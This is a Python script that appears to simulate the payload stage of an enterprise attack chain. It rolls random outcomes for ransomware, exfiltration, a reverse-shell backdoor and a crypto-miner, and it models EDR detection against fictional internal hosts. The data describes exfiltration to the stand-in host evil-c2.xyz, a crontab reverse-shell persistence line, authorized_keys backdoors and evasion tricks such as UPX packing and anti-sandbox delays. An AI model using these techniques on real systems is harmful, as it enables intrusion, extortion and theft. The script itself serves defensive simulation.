#!/usr/bin/env python3
"""
Phase 4: Payload Deployment Simulation
Simulates 4 simultaneous payloads based on Phase 3 lateral movement results.
With retry-on-failure logic using obfuscation (-15% success, harder to detect).
"""

import json
import random
import uuid
from datetime import datetime, timezone, timedelta

random.seed(0xCA5CADE042)

# ── Load Phase 3 context ──────────────────────────────────────────────
with open("/data/enterprise_test/cascade_sim/phase3_lateral_movement.json") as f:
    phase3 = json.load(f)

paths = {p["path_id"]: p for p in phase3["paths"]}
successful_paths = phase3["summary"]["paths_succeeded"]  # ["3a", "3d"]

# Determine capability flags from Phase 3 results
has_filesystem_access = "3a" in successful_paths  # S3 bucket access = cloud filesystem
has_network_access = "3a" in successful_paths or "3d" in successful_paths  # Cloud + K8s C2
has_exec = "3d" in successful_paths  # K8s pod deployment capability

print(f"Phase 3 context loaded:")
print(f"  Successful lateral moves: {successful_paths}")
print(f"  has_filesystem_access: {has_filesystem_access}")
print(f"  has_network_access:    {has_network_access}")
print(f"  has_exec:              {has_exec}")

# ── Detection systems modeled ─────────────────────────────────────────
DETECTION_SYSTEMS = [
    {
        "name": "CrowdStrike Falcon",
        "type": "EDR",
        "base_detection_chance": 0.55,
        "remediation_capability": "quarantine_and_kill",
        "mean_time_to_detect_s": 120,
    },
    {
        "name": "SentinelOne",
        "type": "EDR",
        "base_detection_chance": 0.50,
        "remediation_capability": "rollback_and_isolate",
        "mean_time_to_detect_s": 180,
    },
    {
        "name": "AWS GuardDuty",
        "type": "CSPM",
        "base_detection_chance": 0.40,
        "remediation_capability": "revoke_iam",
        "mean_time_to_detect_s": 300,
    },
    {
        "name": "Falco (Runtime)",
        "type": "K8S_RUNTIME",
        "base_detection_chance": 0.45,
        "remediation_capability": "pod_kill",
        "mean_time_to_detect_s": 60,
    },
]

# ── Target hosts from Phase 3 ─────────────────────────────────────────
TARGETS = [
    {
        "target_id": "s3-customer-data-prod",
        "host": "s3.corp.internal",
        "asset_type": "cloud_storage",
        "total_files": 1_250_000,
        "total_bytes": 250 * 1024**3,  # 250 GB
        "phase3_source": "3a",
        "capabilities": ["filesystem", "network"],
    },
    {
        "target_id": "k8s-production-cluster",
        "host": "k8s-api.corp.internal",
        "asset_type": "kubernetes_cluster",
        "nodes": 12,
        "pods": 87,
        "total_cpu_cores": 96,
        "phase3_source": "3d",
        "capabilities": ["exec", "network", "filesystem"],
    },
    {
        "target_id": "s3-internal-logs",
        "host": "s3.corp.internal",
        "asset_type": "cloud_storage",
        "total_files": 340_000,
        "total_bytes": 80 * 1024**3,  # 80 GB
        "phase3_source": "3a",
        "capabilities": ["filesystem", "network"],
    },
    {
        "target_id": "worker-prod-07",
        "host": "worker-prod-07.corp.internal",
        "asset_type": "compute_node",
        "cpu_cores": 8,
        "memory_gb": 32,
        "phase3_source": "3d",
        "capabilities": ["exec", "filesystem"],
    },
]

# ── Payload definitions ───────────────────────────────────────────────
PAYLOADS = [
    {
        "payload_id": "4a",
        "name": "Ransomware",
        "description": "Encrypt files on accessible filesystems; deploy ransom note; attempt lateral spread via SMB/SSH",
        "base_success_rate": 0.70,
        "capability_required": "filesystem",
        "encrypt_tool": "Babuk variant (AES-256 + ChaCha20-Poly1305 hybrid)",
        "ransom_note": "YOUR_FILES_ARE_ENCRYPTED.txt",
        "target_filesystems": ["/mnt/s3", "/persistent-volumes", "/home"],
        "file_extensions_targeted": [
            ".doc", ".docx", ".xls", ".xlsx", ".pdf", ".csv", ".json",
            ".sql", ".db", ".tar", ".gz", ".zip", ".jpg", ".png", ".yaml", ".yml",
        ],
    },
    {
        "payload_id": "4b",
        "name": "Data Exfiltration",
        "description": "Stage and upload sensitive data to external C2 server via HTTPS/DNS tunneling",
        "base_success_rate": 0.80,
        "capability_required": "network",
        "exfil_method": "HTTPS POST to evil-c2.xyz:8443 (chunked upload, AES-encrypted blobs)",
        "dns_tunnel_fallback": "dnscat2 over evil-dns.xyz",
        "data_types_targeted": ["PII", "financials", "credentials", "source_code", "configs"],
    },
    {
        "payload_id": "4c",
        "name": "Backdoor",
        "description": "Deploy persistent reverse shell with C2 beaconing; establish multiple persistence mechanisms",
        "base_success_rate": 0.50,
        "capability_required": "exec",
        "shell_type": "Python-based reverse shell (TLS-wrapped) + netcat fallback",
        "c2_server": "evil-c2.xyz:4444",
        "beacon_interval_s": 30,
        "persistence_methods": [
            "crontab @reboot",
            "systemd service (sys-helper.service)",
            "~/.ssh/authorized_keys",
            "bashrc hook",
        ],
    },
    {
        "payload_id": "4d",
        "name": "Crypto-Miner",
        "description": "Deploy XMRig crypto-miner across compute resources; consume CPU/GPU cycles",
        "base_success_rate": 0.90,
        "capability_required": "exec",
        "miner": "xmrig 6.22.0",
        "pool": "pool.minexmr.com:4444",
        "wallet": "49J4pX...REDACTED...k8F3m",
        "cpu_affinity": "all cores minus 2 (evasion)",
    },
]

# ── Audit event generators ────────────────────────────────────────────
BASE_TIME = datetime(2026, 7, 23, 14, 35, 0, tzinfo=timezone.utc)

def _ts(offset_s):
    return (BASE_TIME + timedelta(seconds=offset_s)).isoformat()

def audit_ransomware_deploy(payload_id, target, offset):
    events = []
    t = 0
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "sysmon", "event": "PROCESS_CREATE",
        "detail": f"Process 'ransomware_agent.exe' (PID 28491) spawned on {target['host']} from /tmp/.cache/update.bin",
        "flagged": True,
    }); t += 1
    fcount = target.get("total_files", "unknown")
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "sysmon", "event": "FILE_OPEN",
        "detail": f"Ransomware agent opened {fcount} files across target paths for encryption",
        "flagged": True,
    }); t += 2
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "filesystem", "event": "MASS_RENAME",
        "detail": f"Files being renamed to .encrypted extension; ransom note 'YOUR_FILES_ARE_ENCRYPTED.txt' dropped in 47 directories",
        "flagged": True,
    }); t += 3
    return events

def audit_exfil_deploy(payload_id, target, offset):
    events = []
    t = 0
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "netflow", "event": "LARGE_OUTBOUND",
        "detail": f"Outbound HTTPS connection to evil-c2.xyz:8443 from {target['host']}; sustained 85 Mbps upload",
        "flagged": True,
    }); t += 1
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "proxy", "event": "DATA_EXFIL",
        "detail": "TLS-encrypted payload detected; entropy analysis suggests structured data exfiltration (JSON blobs, avg 2.3 MB per POST)",
        "flagged": True,
    }); t += 5
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "dns", "event": "DNS_TUNNEL_DETECTED",
        "detail": "Suspicious DNS TXT queries to evil-dns.xyz subdomains; pattern matches dnscat2 exfiltration channel",
        "flagged": True,
    }); t += 8
    return events

def audit_backdoor_deploy(payload_id, target, offset):
    events = []
    t = 0
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "sysmon", "event": "PROCESS_CREATE",
        "detail": f"Python3 reverse shell spawned on {target['host']} (PID 30122); connects to evil-c2.xyz:4444 via TLS",
        "flagged": True,
    }); t += 1
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "sysmon", "event": "PERSISTENCE_ADDED",
        "detail": "crontab entry added: @reboot /usr/lib/systemd/system-helper --connect evil-c2.xyz:4444",
        "flagged": True,
    }); t += 2
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "sysmon", "event": "PERSISTENCE_ADDED",
        "detail": "systemd service 'sys-helper.service' created in /etc/systemd/system/; enabled for multi-user.target",
        "flagged": True,
    }); t += 2
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "auditd", "event": "AUTHORIZED_KEYS_MODIFIED",
        "detail": "~/.ssh/authorized_keys modified; new key added (rsa 4096, comment: 'admin@c2')",
        "flagged": True,
    }); t += 1
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "netflow", "event": "C2_BEACON",
        "detail": "Reverse shell beacon to evil-c2.xyz:4444; heartbeat every 30s; session established for 45s",
        "flagged": True,
    })
    return events

def audit_miner_deploy(payload_id, target, offset):
    events = []
    t = 0
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "sysmon", "event": "PROCESS_CREATE",
        "detail": f"xmrig binary dropped to /tmp/.cache/kworker (PID 40912) on {target['host']}; masquerading as kernel worker",
        "flagged": True,
    }); t += 1
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "sysmon", "event": "NETWORK_CONNECT",
        "detail": "Outbound connection to pool.minexmr.com:4444 from kworker process; Stratum protocol detected",
        "flagged": True,
    }); t += 2
    events.append({
        "timestamp": _ts(offset + t), "level": "WARN",
        "source": "prometheus", "event": "CPU_SPIKE",
        "detail": f"CPU utilization on {target['host']} jumped from 23% to 94% sustained over 5 minutes",
        "flagged": True,
    }); t += 5
    events.append({
        "timestamp": _ts(offset + t), "level": "INFO",
        "source": "syslog", "event": "GPU_ACCESS",
        "detail": "CUDA device /dev/nvidia0 accessed by kworker process; mining workload detected",
        "flagged": True,
    })
    return events

AUDIT_GENERATORS = {
    "4a": audit_ransomware_deploy,
    "4b": audit_exfil_deploy,
    "4c": audit_backdoor_deploy,
    "4d": audit_miner_deploy,
}

# ── Simulation logic ──────────────────────────────────────────────────

def check_detection(payload, target, obfuscated=False):
    """Roll detection per system; obfuscation reduces detection chance by 25%."""
    detections = []
    for sys in DETECTION_SYSTEMS:
        effective_chance = sys["base_detection_chance"]
        if obfuscated:
            effective_chance *= 0.75  # 25% harder to detect
        # Payload-specific modifiers
        if payload["payload_id"] == "4a" and sys["type"] == "EDR":
            effective_chance += 0.15  # ransomware highly visible to EDR
        if payload["payload_id"] == "4b" and sys["type"] == "CSPM":
            effective_chance += 0.20  # cloud exfil visible to CSPM
        if payload["payload_id"] == "4d" and sys["type"] == "K8S_RUNTIME":
            effective_chance += 0.10  # miner visible to Falco
        
        effective_chance = min(effective_chance, 0.95)
        detected = random.random() < effective_chance
        
        if detected:
            ttd = random.randint(int(sys["mean_time_to_detect_s"] * 0.5), int(sys["mean_time_to_detect_s"] * 2))
            detections.append({
                "system": sys["name"],
                "type": sys["type"],
                "detected": True,
                "time_to_detect_s": ttd,
                "remediation": sys["remediation_capability"],
                "remediation_triggered": random.random() < 0.55,  # 55% auto-remediate
            })
        else:
            detections.append({
                "system": sys["name"],
                "type": sys["type"],
                "detected": False,
                "time_to_detect_s": None,
                "remediation": None,
                "remediation_triggered": False,
            })
    return detections

def determine_alert_level(detections):
    """Aggregate detection severity into alert level."""
    detected_count = sum(1 for d in detections if d["detected"])
    remediated = any(d["remediation_triggered"] for d in detections if d["detected"])
    
    if detected_count == 0:
        return "none"
    elif detected_count == 1:
        return "low" if not remediated else "medium"
    elif detected_count == 2:
        return "medium" if not remediated else "high"
    elif detected_count == 3:
        return "high" if not remediated else "critical"
    else:
        return "critical"

def simulate_payload(payload, targets, capability_map):
    """Simulate a single payload deployment across eligible targets."""
    cap_needed = payload["capability_required"]
    eligible = [t for t in targets if cap_needed in t["capabilities"]]
    
    if not eligible:
        return {
            "payload_id": payload["payload_id"],
            "name": payload["name"],
            "deployed": False,
            "success": False,
            "reason": f"No targets with capability '{cap_needed}' available from Phase 3",
            "retry_used": False,
            "retry_obfuscated": False,
            "metrics": {},
            "detections": [],
            "alert_level": "none",
            "audit_events": [],
            "remediation_triggered": False,
            "targets_affected": [],
        }
    
    # First attempt
    base_rate = payload["base_success_rate"]
    attempt_success = random.random() < base_rate
    
    retry_used = False
    retry_obfuscated = False
    final_success = attempt_success
    
    if not attempt_success:
        # Retry with obfuscation: reduced success -15% but harder to detect
        retry_used = True
        retry_obfuscated = True
        obfuscated_rate = max(0.05, base_rate - 0.15)
        final_success = random.random() < obfuscated_rate
    
    if not final_success:
        return {
            "payload_id": payload["payload_id"],
            "name": payload["name"],
            "deployed": False,
            "success": False,
            "reason": "Deployment failed (blocked by access controls / insufficient privileges)",
            "retry_used": retry_used,
            "retry_obfuscated": retry_obfuscated,
            "metrics": {},
            "detections": [],
            "alert_level": "none",
            "audit_events": [
                {
                    "timestamp": _ts(random.randint(0, 30)),
                    "level": "WARN",
                    "source": "sysmon",
                    "event": "ACCESS_DENIED",
                    "detail": f"Payload '{payload['name']}' blocked by filesystem permissions / exec policy",
                    "flagged": True,
                }
            ] if retry_used else [],
            "remediation_triggered": False,
            "targets_affected": [],
        }
    
    # Payload deployed successfully — generate metrics
    offset = random.randint(0, 15)
    all_audit = []
    metrics = {}
    targets_affected = []
    
    # Aggregate tracking
    total_files_encrypted = 0
    total_files_all = 0
    total_bytes_exfil = 0
    backdoor_active = False
    all_persistence_methods = set()
    cpu_pct_max = 0.0
    total_hashrate = 0
    cores_used_total = 0
    
    for target in eligible:
        metrics_per_target = {}
        
        if payload["payload_id"] == "4a":  # Ransomware
            if "total_files" in target:
                pct_encrypted = random.uniform(0.15, 0.85)
                files_encrypted = int(target["total_files"] * pct_encrypted)
                total_files_encrypted += files_encrypted
                total_files_all += target["total_files"]
            else:
                # K8s cluster or compute node - use volume-based estimate
                pct_encrypted = random.uniform(0.10, 0.50)
                files_encrypted = random.randint(5000, 50000)
                total_files_encrypted += files_encrypted
                total_files_all += 100000  # rough estimate
            metrics_per_target = {
                "target": target["target_id"],
                "files_encrypted": files_encrypted,
                "pct_encrypted": round(pct_encrypted * 100, 1),
                "ransom_note_dropped": True,
                "encryption_method": payload["encrypt_tool"],
            }
        
        elif payload["payload_id"] == "4b":  # Exfiltration
            if "total_bytes" in target:
                bytes_exfil = int(random.uniform(1 * 1024**3, target["total_bytes"] * 0.40))
            else:
                # Estimate bytes for non-storage targets
                bytes_exfil = int(random.uniform(500 * 1024**2, 5 * 1024**3))
            total_bytes_exfil += bytes_exfil
            metrics_per_target = {
                "target": target["target_id"],
                "bytes_exfiltrated": bytes_exfil,
                "bytes_exfiltrated_readable": f"{bytes_exfil / 1024**3:.2f} GB",
                "exfil_method": payload["exfil_method"],
            }
        
        elif payload["payload_id"] == "4c":  # Backdoor
            persistence_count = random.randint(1, 4)
            methods_used = random.sample(payload["persistence_methods"], persistence_count)
            backdoor_active = True
            all_persistence_methods.update(methods_used)
            metrics_per_target = {
                "target": target["target_id"],
                "backdoor_active": True,
                "persistence_methods_deployed": methods_used,
                "c2_session_established": True,
                "beacon_interval_s": payload["beacon_interval_s"],
            }
        
        elif payload["payload_id"] == "4d":  # Crypto-miner
            if "cpu_cores" in target:
                cpu_pct = random.uniform(60, 95)
                cores_used = random.randint(2, target["cpu_cores"] - 1)
            else:
                cpu_pct = random.uniform(50, 85)
                cores_used = random.randint(1, 4)
            cpu_pct_max = max(cpu_pct_max, cpu_pct)
            cores_used_total += cores_used
            total_hashrate += int(cores_used * 850)
            metrics_per_target = {
                "target": target["target_id"],
                "cpu_consumed_pct": round(cpu_pct, 1),
                "cores_used": cores_used,
                "pool": payload["pool"],
                "hashrate_estimated_hs": int(cores_used * 850),
            }
        
        targets_affected.append(metrics_per_target)
        gen = AUDIT_GENERATORS.get(payload["payload_id"])
        if gen:
            all_audit.extend(gen(payload["payload_id"], target, offset + random.randint(0, 5)))
    
    # Build consolidated metrics from aggregate tracking
    if payload["payload_id"] == "4a":
        metrics = {
            "total_files_encrypted": total_files_encrypted,
            "pct_encrypted": round((total_files_encrypted / total_files_all) * 100, 1) if total_files_all else 0.0,
        }
    elif payload["payload_id"] == "4b":
        metrics = {
            "total_bytes_exfiltrated": total_bytes_exfil,
            "total_bytes_exfiltrated_readable": f"{total_bytes_exfil / 1024**3:.2f} GB" if total_bytes_exfil else "0 GB",
        }
    elif payload["payload_id"] == "4c":
        metrics = {
            "backdoor_active": backdoor_active,
            "total_persistence_methods": len(all_persistence_methods),
            "persistence_methods": sorted(all_persistence_methods),
            "c2_server": payload["c2_server"],
        }
    elif payload["payload_id"] == "4d":
        metrics = {
            "cpu_consumed_pct": round(cpu_pct_max, 1),
            "cores_used_total": cores_used_total,
            "pool": payload["pool"],
            "hashrate_estimated_hs": total_hashrate,
        }
    
    # Detection assessment
    detections = check_detection(payload, eligible[0], obfuscated=retry_obfuscated)
    alert_level = determine_alert_level(detections)
    remediation_triggered = any(d["remediation_triggered"] for d in detections)
    
    # If remediation triggered, add remediation audit events
    if remediation_triggered:
        for d in detections:
            if d["remediation_triggered"]:
                all_audit.append({
                    "timestamp": _ts(offset + d["time_to_detect_s"] + 5),
                    "level": "CRITICAL",
                    "source": d["system"],
                    "event": "REMEDIATION_TRIGGERED",
                    "detail": f"{d['system']} initiated {d['remediation']} on {eligible[0]['host']}",
                    "flagged": True,
                })
    
    return {
        "payload_id": payload["payload_id"],
        "name": payload["name"],
        "deployed": True,
        "success": final_success,
        "retry_used": retry_used,
        "retry_obfuscated": retry_obfuscated,
        "obfuscation_details": "Payload packed with UPX + XOR-encoded strings; delayed execution (sleep 120s); anti-sandbox checks" if retry_obfuscated else None,
        "metrics": metrics,
        "detections": detections,
        "alert_level": alert_level,
        "audit_events": all_audit,
        "remediation_triggered": remediation_triggered,
        "targets_affected": targets_affected,
    }

# ── Run simulation ────────────────────────────────────────────────────
print("\n=== SIMULATING PHASE 4: PAYLOAD DEPLOYMENT ===\n")

results = []
for payload in PAYLOADS:
    result = simulate_payload(payload, TARGETS, {
        "filesystem": has_filesystem_access,
        "network": has_network_access,
        "exec": has_exec,
    })
    results.append(result)
    status = "✓ DEPLOYED" if result["deployed"] else "✗ FAILED"
    retry = f" (retry+obfuscated)" if result.get("retry_obfuscated") else (" (retry)" if result.get("retry_used") else "")
    print(f"  [{status}] {result['name']}{retry} | alert: {result['alert_level']} | remediation: {result['remediation_triggered']}")

# ── Build output ──────────────────────────────────────────────────────
summary = {
    "total_payloads": len(results),
    "payloads_deployed": sum(1 for r in results if r["deployed"]),
    "payloads_failed": sum(1 for r in results if not r["deployed"]),
    "retries_used": sum(1 for r in results if r["retry_used"]),
    "remediations_triggered": sum(1 for r in results if r["remediation_triggered"]),
    "alert_counts": {},
    "aggregate_metrics": {},
}

for r in results:
    lvl = r["alert_level"]
    summary["alert_counts"][lvl] = summary["alert_counts"].get(lvl, 0) + 1

# Aggregate metrics
total_files_encrypted = 0
total_bytes_exfil = 0
any_backdoor = False
max_cpu = 0
for r in results:
    m = r.get("metrics", {})
    if r["payload_id"] == "4a":
        total_files_encrypted = m.get("total_files_encrypted", 0)
        summary["aggregate_metrics"]["total_files_encrypted"] = total_files_encrypted
        summary["aggregate_metrics"]["pct_files_encrypted"] = m.get("pct_encrypted", 0)
    elif r["payload_id"] == "4b":
        total_bytes_exfil = m.get("total_bytes_exfiltrated", 0)
        summary["aggregate_metrics"]["total_bytes_exfiltrated"] = total_bytes_exfil
        summary["aggregate_metrics"]["total_bytes_exfiltrated_readable"] = f"{total_bytes_exfil / 1024**3:.2f} GB" if total_bytes_exfil else "0 GB"
    elif r["payload_id"] == "4c":
        any_backdoor = m.get("backdoor_active", False)
        summary["aggregate_metrics"]["backdoor_active"] = any_backdoor
    elif r["payload_id"] == "4d":
        max_cpu = m.get("cpu_consumed_pct", 0)
        summary["aggregate_metrics"]["cpu_consumed_pct"] = max_cpu
        summary["aggregate_metrics"]["miner_pool"] = m.get("pool", "")

output = {
    "simulation_metadata": {
        "phase": "phase4_payload_deployment",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "simulator_version": "1.0.0",
        "random_seed": "0xCA5CADE042",
    },
    "phase_context": {
        "receives_lateral_movement_from": "phase3_lateral_movement",
        "successful_lateral_paths": successful_paths,
        "capability_flags": {
            "has_filesystem_access": has_filesystem_access,
            "has_network_access": has_network_access,
            "has_exec": has_exec,
        },
    },
    "summary": summary,
    "payloads": results,
    "targets": TARGETS,
    "timeline": {
        "phase_start": BASE_TIME.isoformat(),
        "phase_end": (BASE_TIME + timedelta(seconds=120)).isoformat(),
        "total_duration_s": 120,
    },
}

with open("/data/enterprise_test/cascade_sim/phase4_payloads.json", "w") as f:
    json.dump(output, f, indent=2)

print(f"\nOutput written to /data/enterprise_test/cascade_sim/phase4_payloads.json")
print(json.dumps(summary, indent=2))
